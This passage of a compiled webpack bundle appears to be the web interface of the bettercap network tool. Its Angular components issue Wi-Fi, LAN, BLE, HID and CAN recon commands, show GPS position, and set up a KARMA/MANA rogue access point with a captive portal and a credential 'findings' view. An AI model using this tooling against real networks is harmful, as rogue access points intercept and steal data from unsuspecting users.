GJhY2tncm91bmQtY2xpcDogcGFkZGluZy1ib3g7XG4gIGJvcmRlci1yYWRpdXM6IC4yNXJlbTtcbiAgdHJhbnNpdGlvbjogYm94LXNoYWRvdyAuMTVzIGVhc2UtaW4tb3V0O1xufVxuLmlucHV0LWdyb3VwID4gLmN1c3RvbS1yYW5nZSB7XG4gIHBvc2l0aW9uOiByZWxhdGl2ZTtcbiAgLW1zLWZsZXg6IDEgMSBhdXRvO1xuICBmbGV4OiAxIDEgYXV0bztcbiAgd2lkdGg6IDElO1xuICBtYXJnaW4tYm90dG9tOiAwO1xufVxuLmlucHV0LWdyb3VwID4gLmN1c3RvbS1yYW5nZTpmb2N1cyB7XG4gIHotaW5kZXg6IDM7XG59XG4uaW5wdXQtZ3JvdXAtc20gPiAuY3VzdG9tLXJhbmdlIHtcbiAgaGVpZ2h0OiBjYWxjKDEuODEyNXJlbSArIDJweCk7XG4gIHBhZGRpbmc6IDAgLjVyZW07XG4gIGZvbnQtc2l6ZTogLjg3NXJlbTtcbiAgbGluZS1oZWlnaHQ6IDEuNTtcbiAgYm9yZGVyLXJhZGl1czogLjJyZW07XG59XG4uaW5wdXQtZ3JvdXAtbGcgPiAuY3VzdG9tLXJhbmdlIHtcbiAgaGVpZ2h0OiBjYWxjKDIuODc1cmVtICsgMnB4KTtcbiAgcGFkZGluZy1sZWZ0OiAwIDFyZW07XG4gIGZvbnQtc2l6ZTogMS4yNXJlbTtcbiAgbGluZS1oZWlnaHQ6IDEuNTtcbiAgYm9yZGVyLXJhZGl1czogLjNyZW07XG59XG4uaW5wdXQtZ3JvdXAgPiAuY3VzdG9tLXJhbmdlOm5vdCg6bGFzdC1jaGlsZCkge1xuICBib3JkZXItdG9wLXJpZ2h0LXJhZGl1czogMDtcbiAgYm9yZGVyLWJvdHRvbS1yaWdodC1yYWRpdXM6IDA7XG59XG4uaW5wdXQtZ3JvdXAgPiAuY3VzdG9tLXJhbmdlOm5vdCg6Zmlyc3QtY2hpbGQpIHtcbiAgYm9yZGVyLXRvcC1sZWZ0LXJhZGl1czogMDtcbiAgYm9yZGVyLWJvdHRvbS1sZWZ0LXJhZGl1czogMDtcbn1cblxuXG4iLCIub21uaWJhciB7XG4gIHBhZGRpbmc6IDVweDtcbiAgcGFkZGluZy10b3A6IDA7XG4gIGJhY2tncm91bmQtY29sb3I6ICMzNDNhNDA7XG4gIHBhZGRpbmctYm90dG9tOiAxMHB4O1xufVxuLm9tbmliYXIgYnV0dG9uIHtcbiAgYmFja2dyb3VuZC1jb2xvcjogIzMzMztcbiAgY29sb3I6ICM5OTk7XG59XG4ub21uaWJhciBpbnB1dCxcbi5vbW5pYmFyIHNlbGVjdCxcbi5vbW5pYmFyIGxhYmVsIHtcbiAgYmFja2dyb3VuZC1jb2xvcjogIzMzMztcbiAgYm9yZGVyOiAxcHggc29saWQgIzM1MzUzNTtcbiAgY29sb3I6ICNhYWE7XG59XG4ub21uaWJhciBzZWxlY3Qge1xuICBmb250LXNpemU6IDAuOHJlbTtcbn1cbi5vbW5pYmFyIC5pbnB1dC1ncm91cC10ZXh0IHtcbiAgYm9yZGVyOiAxcHggc29saWQgIzM1MzUzNTtcbiAgYmFja2dyb3VuZC1jb2xvcjogIzMzMztcbiAgY29sb3I6ICM5OTk7XG59XG5cbi5pbnB1dC1ncm91cCA+IC5jdXN0b20tcmFuZ2Uge1xuICBkaXNwbGF5OiBibG9jaztcbiAgaGVpZ2h0OiBjYWxjKDIuMjVyZW0gKyAycHgpO1xuICBwYWRkaW5nOiAwIDAuNzVyZW07XG4gIGZvbnQtc2l6ZTogMXJlbTtcbiAgbGluZS1oZWlnaHQ6IDEuNTtcbiAgYmFja2dyb3VuZC1jbGlwOiBwYWRkaW5nLWJveDtcbiAgYm9yZGVyLXJhZGl1czogMC4yNXJlbTtcbiAgdHJhbnNpdGlvbjogYm94LXNoYWRvdyAwLjE1cyBlYXNlLWluLW91dDtcbn1cblxuLmlucHV0LWdyb3VwID4gLmN1c3RvbS1yYW5nZSB7XG4gIHBvc2l0aW9uOiByZWxhdGl2ZTtcbiAgLW1zLWZsZXg6IDEgMSBhdXRvO1xuICBmbGV4OiAxIDEgYXV0bztcbiAgd2lkdGg6IDElO1xuICBtYXJnaW4tYm90dG9tOiAwO1xufVxuXG4uaW5wdXQtZ3JvdXAgPiAuY3VzdG9tLXJhbmdlOmZvY3VzIHtcbiAgei1pbmRleDogMztcbn1cblxuLmlucHV0LWdyb3VwLXNtID4gLmN1c3RvbS1yYW5nZSB7XG4gIGhlaWdodDogY2FsYygxLjgxMjVyZW0gKyAycHgpO1xuICBwYWRkaW5nOiAwIDAuNXJlbTtcbiAgZm9udC1zaXplOiAwLjg3NXJlbTtcbiAgbGluZS1oZWlnaHQ6IDEuNTtcbiAgYm9yZGVyLXJhZGl1czogMC4ycmVtO1xufVxuXG4uaW5wdXQtZ3JvdXAtbGcgPiAuY3VzdG9tLXJhbmdlIHtcbiAgaGVpZ2h0OiBjYWxjKDIuODc1cmVtICsgMnB4KTtcbiAgcGFkZGluZy1sZWZ0OiAwIDFyZW07XG4gIGZvbnQtc2l6ZTogMS4yNXJlbTtcbiAgbGluZS1oZWlnaHQ6IDEuNTtcbiAgYm9yZGVyLXJhZGl1czogMC4zcmVtO1xufVxuXG4uaW5wdXQtZ3JvdXAgPiAuY3VzdG9tLXJhbmdlOm5vdCg6bGFzdC1jaGlsZCkge1xuICBib3JkZXItdG9wLXJpZ2h0LXJhZGl1czogMDtcbiAgYm9yZGVyLWJvdHRvbS1yaWdodC1yYWRpdXM6IDA7XG59XG5cbi5pbnB1dC1ncm91cCA+IC5jdXN0b20tcmFuZ2U6bm90KDpmaXJzdC1jaGlsZCkge1xuICBib3JkZXItdG9wLWxlZnQtcmFkaXVzOiAwO1xuICBib3JkZXItYm90dG9tLWxlZnQtcmFkaXVzOiAwO1xufSJdfQ== */"

/***/ }),

/***/ "./src/app/components/omnibar/omnibar.component.ts":
/*!*********************************************************!*\
  !*** ./src/app/components/omnibar/omnibar.component.ts ***!
  \*********************************************************/
/*! exports provided: OmnibarComponent */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "OmnibarComponent", function() { return OmnibarComponent; });
/* harmony import */ var tslib__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! tslib */ "./node_modules/tslib/tslib.es6.js");
/* harmony import */ var _angular_core__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! @angular/core */ "./node_modules/@angular/core/fesm5/core.js");
/* harmony import */ var _angular_router__WEBPACK_IMPORTED_MODULE_2__ = __webpack_require__(/*! @angular/router */ "./node_modules/@angular/router/fesm5/router.js");
/* harmony import */ var rxjs_operators__WEBPACK_IMPORTED_MODULE_3__ = __webpack_require__(/*! rxjs/operators */ "./node_modules/rxjs/_esm5/operators/index.js");
/* harmony import */ var _services_omnibar_service__WEBPACK_IMPORTED_MODULE_4__ = __webpack_require__(/*! ../../services/omnibar.service */ "./src/app/services/omnibar.service.ts");
/* harmony import */ var _services_api_service__WEBPACK_IMPORTED_MODULE_5__ = __webpack_require__(/*! ../../services/api.service */ "./src/app/services/api.service.ts");
/* harmony import */ var ngx_toastr__WEBPACK_IMPORTED_MODULE_6__ = __webpack_require__(/*! ngx-toastr */ "./node_modules/ngx-toastr/fesm5/ngx-toastr.js");







// due to https://github.com/ng-bootstrap/ng-bootstrap/issues/917
var handlers = [];
var params = [];
var OmnibarComponent = /** @class */ (function () {
    function OmnibarComponent(svc, api, toastr, router) {
        this.svc = svc;
        this.api = api;
        this.toastr = toastr;
        this.router = router;
        this.modules = {};
        this.clearCmd = "";
        this.restorePause = false;
        this.withCmd = false;
        this.withLimit = false;
        this.withIfaces = false;
        this.enabled = {};
        this.cmd = '';
        this.ifaces = [];
        this.rest = null;
        this.configs = {
            '/lan': {
                'modules': {
                    'net.recon': 'net.recon',
                    'net.probe': 'net.probe'
                },
                'clearCmd': 'net.clear',
                'withCmd': true
            },
            '/wifi': {
                'modules': { 'wifi': 'wifi.recon' },
                'clearCmd': 'wifi.clear',
                'withCmd': true,
                'withIfaces': true
            },
            '/ble': {
                'modules': { 'ble.recon': 'ble.recon' },
                'clearCmd': 'ble.clear',
                'withCmd': true
            },
            '/hid': {
                'modules': { 'hid': 'hid.recon' },
                'clearCmd': 'hid.clear',
                'withCmd': true,
            },
            '/can': {
                'modules': { 'can': 'can.recon' },
                'clearCmd': 'can.clear',
                'withCmd': true,
            },
            '/gps': {
                'modules': { 'gps': 'gps' },
                'withCmd': true,
            },
            '/caplets': {
                'withCmd': true
            },
            '/advanced': {
                'withCmd': true
            },
            '/events': {
                'clearCmd': 'events.clear',
                'withCmd': true,
                'withLimit': true
            },
        };
    }
    OmnibarComponent.prototype.ngOnInit = function () {
        var _this = this;
        this.router.events
            .subscribe(function (event) {
            if (event instanceof _angular_router__WEBPACK_IMPORTED_MODULE_2__["NavigationStart"]) {
                _this.updateState(event.url);
            }
        });
        this.updateState(this.router.url);
        this.update();
        this.api.onNewData.subscribe(function (session) {
            _this.update();
            if (_this.restorePause) {
                _this.restorePause = false;
                _this.api.paused = true;
            }
        });
    };
    OmnibarComponent.prototype.showRecordModal = function () {
        $('#recordFile').val('~/bettercap-session.record');
        // https://stackoverflow.com/questions/10636667/bootstrap-modal-appearing-under-background
        $('#recordModal').appendTo('body').modal('show');
    };
    OmnibarComponent.prototype.doRecord = function () {
        $('#recordModal').modal('hide');
        var file = $('#recordFile').val();
        this.api.cmd("api.rest.record " + file);
    };
    OmnibarComponent.prototype.stopRecording = function () {
        this.api.cmd("api.rest.record off");
    };
    OmnibarComponent.prototype.showReplayModal = function () {
        $('#replayFile').val('~/bettercap-session.record');
        // https://stackoverflow.com/questions/10636667/bootstrap-modal-appearing-under-background
        $('#replayModal').appendTo('body').modal('show');
    };
    OmnibarComponent.prototype.doReplay = function () {
        $('#replayModal').modal('hide');
        var file = $('#replayFile').val();
        this.api.cmd("api.rest.replay " + file);
        this.rest.state.load_progress = 0.0;
        $('#loadingModal').appendTo('body').modal({
            backdrop: 'static',
            keyboard: false
        });
    };
    OmnibarComponent.prototype.curReplaytime = function () {
        var cur = new Date(Date.parse(this.api.session.polled_at));
        var start = new Date(Date.parse(this.rest.state.rec_started));
        var diff = cur.getTime() - start.getTime();
        return String(Math.floor(diff / 1000));
    };
    OmnibarComponent.prototype.setReplayFrame = function (frame) {
        this.rest.state.rec_cur_frame =
            this.api.sessionFrom =
                this.api.eventsFrom = frame;
        var wasPaused = this.api.paused;
        // unpause, wait for an update and restore pause if needed
        this.api.paused = false;
        if (wasPaused) {
            this.restorePause = true;
        }
    };
    OmnibarComponent.prototype.stopReplaying = function () {
        this.api.cmd("api.rest.replay off");
    };
    OmnibarComponent.prototype.replayPerc = function () {
        var perc = parseInt(String((this.rest.state.rec_cur_frame / this.rest.state.rec_frames) * 100));
        return String(perc);
    };
    OmnibarComponent.prototype.updateState = function (url) {
        this.modules = {};
        this.clearCmd = '';
        this.withCmd = true;
        this.withLimit = false;
        this.withIfaces = false;
        for (var path in this.configs) {
            if (url.indexOf(path) === 0) {
                for (var attr in this.configs[path]) {
                    this[attr] = this.configs[path][attr];
                }
                return;
            }
        }
    };
    OmnibarComponent.prototype.update = function () {
        this.rest = this.api.module('api.rest');
        if (this.rest.state.load_progress == 100.0) {
            $('#loadingModal').modal('hide');
        }
        handlers = [];
        params = [];
        for (var i = 0; i < this.api.session.modules.length; i++) {
            var mod = this.api.session.modules[i];
            this.enabled[mod.name] = mod.running;
            for (var j = 0; j < mod.handlers.length; j++) {
                handlers.push(mod.handlers[j].name);
            }
            for (var name_1 in mod.parameters) {
                params.push(mod.parameters[name_1].name);
            }
        }
        this.ifaces = [];
        for (var i = 0; i < this.api.session.interfaces.length; i++) {
            var iface = this.api.session.interfaces[i];
            if (iface.addresses.length == 0 && !iface.flags.includes('LOOPBACK')) {
                this.ifaces.push(iface);
            }
        }
    };
    OmnibarComponent.prototype.ngOnDestroy = function () {
    };
    OmnibarComponent.prototype.onClearClicked = function () {
        if (confirm("This will clear the records from both the API and the UI, continue?")) {
            this.api.cmd(this.clearCmd);
        }
    };
    OmnibarComponent.prototype.isWifiIface = function (iface) {
        var wif = this.api.session.env.data['wifi.interface'];
        if (wif == '') {
            return iface.name == this.api.session.interface.hostname;
        }
        return iface.name == wif;
    };
    OmnibarComponent.prototype.onSetWifiInterface = function (name) {
        this.api.cmd('set wifi.interface ' + name);
        this.toastr.info("Set wifi.interface to " + name);
    };
    OmnibarComponent.prototype.onModuleToggleClicked = function (mod) {
        this.update();
        var toggle = this.enabled[mod.key] ? 'off' : 'on';
        var selected = $('#wifiiface').val();
        var bar = this;
        var cb = function () {
            bar.enabled[mod.key] = !bar.enabled[mod.key];
            bar.api.cmd(mod.value + ' ' + toggle);
        };
        if (selected && toggle == 'on' && this.withIfaces) {
            this.api.cmd('set wifi.interface ' + selected, true).subscribe(function (val) {
                cb();
            }, function (error) {
                cb();
            }, function () { });
        }
        else {
            cb();
        }
    };
    OmnibarComponent.prototype.searchCommand = function (text$) {
        return text$.pipe(Object(rxjs_operators__WEBPACK_IMPORTED_MODULE_3__["distinctUntilChanged"])(), Object(rxjs_operators__WEBPACK_IMPORTED_MODULE_3__["map"])(function (term) {
            if (term.length < 2)
                return [];
            var lwr = term.toLowerCase();
            if (lwr.indexOf('set ') === 0) {
                var par_1 = lwr.substring(4);
                return params
                    .filter(function (p) { return p.toLowerCase().indexOf(par_1) > -1; })
                    .map(function (p) { return 'set ' + p; });
            }
            return handlers.filter(function (h) { return h.toLowerCase().indexOf(lwr) > -1; });
        }));
    };
    OmnibarComponent.prototype.onCmd = function () {
        var cmd = this.cmd.trim();
        if (cmd.length > 0) {
            this.cmd = '';
            this.api.cmd(cmd);
        }
    };
    OmnibarComponent = tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Component"])({
            selector: 'omnibar',
            template: __webpack_require__(/*! ./omnibar.component.html */ "./src/app/components/omnibar/omnibar.component.html"),
            styles: [__webpack_require__(/*! ./omnibar.component.scss */ "./src/app/components/omnibar/omnibar.component.scss")]
        }),
        tslib__WEBPACK_IMPORTED_MODULE_0__["__metadata"]("design:paramtypes", [_services_omnibar_service__WEBPACK_IMPORTED_MODULE_4__["OmniBarService"], _services_api_service__WEBPACK_IMPORTED_MODULE_5__["ApiService"], ngx_toastr__WEBPACK_IMPORTED_MODULE_6__["ToastrService"], _angular_router__WEBPACK_IMPORTED_MODULE_2__["Router"]])
    ], OmnibarComponent);
    return OmnibarComponent;
}());



/***/ }),

/***/ "./src/app/components/position/position.component.html":
/*!*************************************************************!*\
  !*** ./src/app/components/position/position.component.html ***!
  \*************************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = "<div style=\"height:100%\">\n\n  <table class=\"table table-sm table-dark\">\n    <tbody>\n      <tr>\n        <td with=\"1%\" *ngIf=\"!running\">\n          <span class=\"badge badge-danger\">\n            Not running\n          </span> \n        </td>\n\n        <ng-container *ngIf=\"running\">\n          <td with=\"1%\" *ngIf=\"api.session.gps.NumSatellites == 0\">\n            <span class=\"badge badge-danger\">\n              No satellites\n            </span> \n          </td>\n\n          <th with=\"1%\" *ngIf=\"api.session.gps.NumSatellites > 0\">Updated</th>\n          <td *ngIf=\"api.session.gps.NumSatellites > 0\">\n            {{ api.session.gps.Updated | date:'HH:mm:ss' }} \n          </td>\n\n          <ng-container *ngFor=\"let gps of api.session.gps | keyvalue\">\n            <ng-container *ngIf=\"gps.key != 'NumSatellites' && gps.key != 'Updated'\">\n              <th with=\"1%\">{{ gps.key }}</th>\n              <td>{{ gps.value }}</td>\n            </ng-container>\n          </ng-container>\n        </ng-container>\n\n      </tr>\n    </tbody>\n  </table>\n\n  <div id=\"map\" class=\"map\" [hidden]=\"!running\"></div>\n</div>\n"

/***/ }),

/***/ "./src/app/components/position/position.component.scss":
/*!*************************************************************!*\
  !*** ./src/app/components/position/position.component.scss ***!
  \*************************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = "div.map {\n  width: 100%;\n  height: 95%;\n}\n/*# sourceMappingURL=data:application/json;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbIi9ob21lL2V2aWxzb2NrZXQvTGFiL2JldHRlcmNhcC91aS9zcmMvYXBwL2NvbXBvbmVudHMvcG9zaXRpb24vcG9zaXRpb24uY29tcG9uZW50LnNjc3MiLCJzcmMvYXBwL2NvbXBvbmVudHMvcG9zaXRpb24vcG9zaXRpb24uY29tcG9uZW50LnNjc3MiXSwibmFtZXMiOltdLCJtYXBwaW5ncyI6IkFBQUE7RUFDSSxXQUFBO0VBQ0EsV0FBQTtBQ0NKIiwiZmlsZSI6InNyYy9hcHAvY29tcG9uZW50cy9wb3NpdGlvbi9wb3NpdGlvbi5jb21wb25lbnQuc2NzcyIsInNvdXJjZXNDb250ZW50IjpbImRpdi5tYXAge1xuICAgIHdpZHRoOiAxMDAlO1xuICAgIGhlaWdodDogOTUlO1xufVxuIiwiZGl2Lm1hcCB7XG4gIHdpZHRoOiAxMDAlO1xuICBoZWlnaHQ6IDk1JTtcbn0iXX0= */"

/***/ }),

/***/ "./src/app/components/position/position.component.ts":
/*!***********************************************************!*\
  !*** ./src/app/components/position/position.component.ts ***!
  \***********************************************************/
/*! exports provided: PositionComponent */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "PositionComponent", function() { return PositionComponent; });
/* harmony import */ var tslib__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! tslib */ "./node_modules/tslib/tslib.es6.js");
/* harmony import */ var _angular_core__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! @angular/core */ "./node_modules/@angular/core/fesm5/core.js");
/* harmony import */ var _services_api_service__WEBPACK_IMPORTED_MODULE_2__ = __webpack_require__(/*! ../../services/api.service */ "./src/app/services/api.service.ts");
/* harmony import */ var _services_omnibar_service__WEBPACK_IMPORTED_MODULE_3__ = __webpack_require__(/*! ../../services/omnibar.service */ "./src/app/services/omnibar.service.ts");




var PositionComponent = /** @class */ (function () {
    function PositionComponent(api, omnibar) {
        this.api = api;
        this.omnibar = omnibar;
        this.running = false;
        this.subscriptions = [];
        this.update();
    }
    PositionComponent.prototype.ngOnInit = function () {
        var _this = this;
        this.subscriptions = [
            this.api.onNewData.subscribe(function (session) {
                _this.update();
            })
        ];
        this.map = new ol.Map({
            target: 'map',
            layers: [
                new ol.layer.Tile({
                    source: new ol.source.OSM()
                })
            ],
            view: new ol.View({
                center: ol.proj.fromLonLat([this.api.session.gps.Longitude, this.api.session.gps.Latitude]),
                zoom: 18
            })
        });
        this.addMarker(this.api.session.gps.Latitude, this.api.session.gps.Longitude);
    };
    PositionComponent.prototype.ngOnDestroy = function () {
        for (var i = 0; i < this.subscriptions.length; i++) {
            this.subscriptions[i].unsubscribe();
        }
        this.subscriptions = [];
    };
    PositionComponent.prototype.addMarker = function (lat, lng) {
        var iconMarkerStyle = new ol.style.Style({
            image: new ol.style.Icon({
                opacity: 1.0,
                scale: 0.1,
                src: '/assets/images/logo.png'
            })
        });
        var vectorLayer = new ol.layer.Vector({
            source: new ol.source.Vector({
                features: [new ol.Feature({
                        geometry: new ol.geom.Point(ol.proj.transform([lng, lat], 'EPSG:4326', 'EPSG:3857')),
                    })]
            }),
            style: iconMarkerStyle
        });
        if (this.prevMarker) {
            this.map.removeLayer(this.prevMarker);
        }
        this.map.addLayer(vectorLayer);
        this.prevMarker = vectorLayer;
    };
    /*
    https://www.maps.ie/map-my-route/

    idx: number = 0;
    steps: any = [
        [40.861793161679294,-73.04730981588365],[40.861793,-73.047311],[40.862143,-73.04736],[40.862143,-73.04736],[40.862492,-73.047415],[40.862492,-73.047415],[40.862842,-73.047465],[40.862842,-73.047465],[40.863002,-73.047493],[40.863002,-73.047493],[40.863337,-73.04756],[40.863337,-73.04756],[40.863593,-73.047618],[40.863593,-73.047618],[40.863881,-73.047683],[40.863891,-73.047619],[40.863891,-73.047619],[40.863881,-73.047683],[40.864028,-73.047655],[40.86417,-73.047699],[40.86417,-73.047699],[40.86441,-73.047774],[40.864478,-73.04785],[40.864477,-73.04775],[40.864477,-73.04775],[40.864478,-73.04785],[40.864809,-73.047897],[40.864809,-73.047897],[40.865154,-73.047946],[40.865154,-73.047946],[40.865536,-73.048015],[40.865536,-73.048015],[40.865798,-73.048062],[40.865808,-73.047966],[40.865808,-73.047966],[40.865851,-73.047547],[40.865851,-73.047547],[40.865907,-73.047013],[40.865907,-73.047013],[40.865959,-73.046432],[40.865959,-73.046432],[40.86598,-73.046222],[40.866253,-73.046266],[40.866253,-73.046266],[40.866527,-73.046309],[40.866527,-73.046309],[40.866741,-73.046424],[40.866775,-73.046513],[40.866771,-73.046557],[40.866771,-73.046557],[40.866715,-73.047177],[40.866715,-73.047177],[40.866682,-73.047523],[40.866682,-73.047523],[40.86666,-73.0476],[40.866528,-73.047892],[40.866528,-73.047892],[40.866477,-73.048318],[40.866477,-73.048318],[40.86644,-73.048698],[40.86644,-73.048698],[40.866401,-73.0491],[40.866401,-73.0491],[40.866349,-73.049643],[40.866349,-73.049643],[40.86633,-73.049841],[40.866261,-73.049828],[40.866261,-73.049828],[40.866151,-73.049807],[40.866151,-73.049807],[40.865965,-73.049772],[40.865965,-73.049772],[40.865747,-73.04973],[40.865747,-73.04973],[40.865402,-73.049664],[40.865402,-73.049664],[40.865034,-73.049664],[40.865034,-73.049664],[40.865005,-73.049665],[40.864982,-73.049925],[40.864982,-73.049925],[40.864939,-73.050328],[40.864939,-73.050328],[40.864922,-73.050414],[40.864824,-73.050632],[40.864723,-73.05079],[40.864723,-73.05079],[40.864586,-73.051003],[40.864586,-73.051003],[40.86468,-73.050856],[40.864367,-73.050821],[40.864367,-73.050821],[40.86468,-73.050856],[40.864824,-73.050632],[40.864113,-73.050546],[40.864113,-73.050546],[40.864005,-73.050533],[40.864005,-73.050533],[40.864005,-73.050533]
    ];
    */
    PositionComponent.prototype.update = function () {
        this.running = this.api.module('gps').running;
        if (this.map) {
            /*
            let step = this.steps[this.idx++ % this.steps.length];
            this.api.session.gps.Longitude = step[1];
            this.api.session.gps.Latitude = step[0];
            */
            this.addMarker(this.api.session.gps.Latitude, this.api.session.gps.Longitude);
            var view = this.map.getView();
            view.setCenter(ol.proj.fromLonLat([this.api.session.gps.Longitude, this.api.session.gps.Latitude]));
        }
    };
    PositionComponent = tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Component"])({
            selector: 'ui-position',
            template: __webpack_require__(/*! ./position.component.html */ "./src/app/components/position/position.component.html"),
            styles: [__webpack_require__(/*! ./position.component.scss */ "./src/app/components/position/position.component.scss")]
        }),
        tslib__WEBPACK_IMPORTED_MODULE_0__["__metadata"]("design:paramtypes", [_services_api_service__WEBPACK_IMPORTED_MODULE_2__["ApiService"], _services_omnibar_service__WEBPACK_IMPORTED_MODULE_3__["OmniBarService"]])
    ], PositionComponent);
    return PositionComponent;
}());



/***/ }),

/***/ "./src/app/components/rectime.pipe.ts":
/*!********************************************!*\
  !*** ./src/app/components/rectime.pipe.ts ***!
  \********************************************/
/*! exports provided: RecTimePipe */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "RecTimePipe", function() { return RecTimePipe; });
/* harmony import */ var tslib__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! tslib */ "./node_modules/tslib/tslib.es6.js");
/* harmony import */ var _angular_core__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! @angular/core */ "./node_modules/@angular/core/fesm5/core.js");


var RecTimePipe = /** @class */ (function () {
    function RecTimePipe() {
    }
    // https://www.tutorialspoint.com/How-to-convert-seconds-to-HH-MM-SS-with-JavaScript
    RecTimePipe.prototype.transform = function (sec) {
        if (sec === void 0) { sec = 0; }
        var hrs = Math.floor(sec / 3600);
        var min = Math.floor((sec - (hrs * 3600)) / 60);
        var seconds = sec - (hrs * 3600) - (min * 60);
        seconds = Math.round(seconds * 100) / 100;
        var result = String(hrs < 10 ? "0" + hrs : hrs);
        result += ":" + (min < 10 ? "0" + min : min);
        result += ":" + (seconds < 10 ? "0" + seconds : seconds);
        return result;
    };
    RecTimePipe = tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Pipe"])({ name: 'rectime' })
    ], RecTimePipe);
    return RecTimePipe;
}());



/***/ }),

/***/ "./src/app/components/rogue-ap/rogue-ap.component.html":
/*!*************************************************************!*\
  !*** ./src/app/components/rogue-ap/rogue-ap.component.html ***!
  \*************************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = "<div class=\"rogue-ap\">\n\n  <div *ngIf=\"error\" class=\"alert alert-danger alert-dismissible fade show rogue-alert\" role=\"alert\">\n    <i class=\"fas fa-exclamation-triangle\"></i> {{ error }}\n    <button type=\"button\" class=\"close\" (click)=\"error = ''\" aria-label=\"Close\">\n      <span aria-hidden=\"true\">&times;</span>\n    </button>\n  </div>\n\n  <div *ngIf=\"status\" class=\"alert alert-success alert-dismissible fade show rogue-alert\" role=\"alert\">\n    <i class=\"fas fa-check-circle\"></i> {{ status }}\n    <button type=\"button\" class=\"close\" (click)=\"status = ''\" aria-label=\"Close\">\n      <span aria-hidden=\"true\">&times;</span>\n    </button>\n  </div>\n\n  <!-- SETUP VIEW -->\n  <ng-container *ngIf=\"!snapshot.running\">\n    <div class=\"rogue-header\">\n      <div>\n        <h4 class=\"mb-1\"><i class=\"fas fa-broadcast-tower\"></i> Rogue AP</h4>\n        <small class=\"text-muted\">Configure, preflight and start a KARMA/MANA rogue access point.</small>\n      </div>\n    </div>\n\n    <ng-container *ngTemplateOutlet=\"configBlock\"></ng-container>\n\n    <div *ngIf=\"hasFindings()\" class=\"rogue-last-findings\">\n      <button type=\"button\" class=\"btn btn-sm btn-outline-info\" (click)=\"showLastFindings = !showLastFindings\">\n        <i class=\"fas\" [ngClass]=\"showLastFindings ? 'fa-angle-down' : 'fa-angle-right'\"></i>\n        Last session findings ({{ findingsTotal() }})\n      </button>\n      <div *ngIf=\"showLastFindings\" class=\"mt-2\">\n        <ng-container *ngTemplateOutlet=\"findingsBlock\"></ng-container>\n      </div>\n    </div>\n  </ng-container>\n\n  <!-- RUNNING VIEW -->\n  <ng-container *ngIf=\"snapshot.running\">\n    <div class=\"rogue-status-card\">\n      <div class=\"rogue-status-main\">\n        <span class=\"badge badge-success\">RUNNING</span>\n        <strong class=\"rogue-ssid\">{{ snapshot.ssid || '(no base SSID)' }}</strong>\n        <span class=\"mono text-muted\">{{ snapshot.bssid }}</span>\n        <span class=\"badge badge-secondary\">ch {{ snapshot.channel }}</span>\n        <span class=\"badge badge-info\">{{ snapshot.encryption }}</span>\n        <span class=\"text-muted small\" *ngIf=\"snapshot.started_at\">started {{ timeLabel(snapshot.started_at) }}</span>\n      </div>\n      <div class=\"rogue-status-actions\">\n        <button type=\"button\" class=\"btn btn-sm btn-outline-light\" (click)=\"liveTab == 'config' ? closeConfig() : openConfig()\">\n          <i class=\"fas\" [ngClass]=\"liveTab == 'config' ? 'fa-times' : 'fa-cog'\"></i>\n          {{ liveTab == 'config' ? 'Close' : 'Configure' }}\n        </button>\n        <button type=\"button\" class=\"btn btn-sm btn-danger\" [disabled]=\"stopping\" (click)=\"stop()\">\n          <i class=\"fas\" [ngClass]=\"stopping ? 'fa-spinner fa-spin' : 'fa-stop'\"></i>\n          {{ stopping ? 'Stopping...' : 'Stop Rogue AP' }}\n        </button>\n      </div>\n    </div>\n\n    <div class=\"rogue-status-meta\">\n      <span *ngIf=\"snapshot.interface\"><strong>iface:</strong> {{ snapshot.interface }}</span>\n      <span><strong>karma:</strong> {{ snapshot.karma ? 'on' : 'off' }}</span>\n      <span><strong>loud:</strong> {{ snapshot.loud ? 'on' : 'off' }}</span>\n      <span><strong>hidden:</strong> {{ snapshot.hidden ? 'on' : 'off' }}</span>\n      <span><strong>dhcp:</strong> {{ snapshot.dhcp ? 'on' : 'off' }}</span>\n      <span *ngIf=\"snapshot.subnet\"><strong>subnet:</strong> {{ snapshot.subnet }}</span>\n      <span><strong>NAT:</strong> {{ snapshot.nat ? 'on' : 'off' }}</span>\n      <span *ngIf=\"snapshot.upstream\"><strong>upstream:</strong> {{ snapshot.upstream }}</span>\n      <span *ngIf=\"snapshot.captive_portal\"><strong>portal:</strong> {{ snapshot.captive_portal }}</span>\n    </div>\n\n    <ul class=\"nav nav-tabs rogue-tabs\">\n      <li class=\"nav-item\">\n        <a href=\"javascript:void(0)\" class=\"nav-link\" [class.active]=\"liveTab == 'clients'\" (click)=\"liveTab = 'clients'\">\n          <i class=\"fas fa-users\"></i> Clients\n          <span class=\"badge badge-pill badge-danger\">{{ snapshot.clients.length }}</span>\n        </a>\n      </li>\n      <li class=\"nav-item\">\n        <a href=\"javascript:void(0)\" class=\"nav-link\" [class.active]=\"liveTab == 'findings'\" (click)=\"liveTab = 'findings'\">\n          <i class=\"fas fa-key\"></i> Findings\n          <span class=\"badge badge-pill badge-warning\">{{ findingsTotal() }}</span>\n        </a>\n      </li>\n      <li class=\"nav-item\">\n        <a href=\"javascript:void(0)\" class=\"nav-link\" [class.active]=\"liveTab == 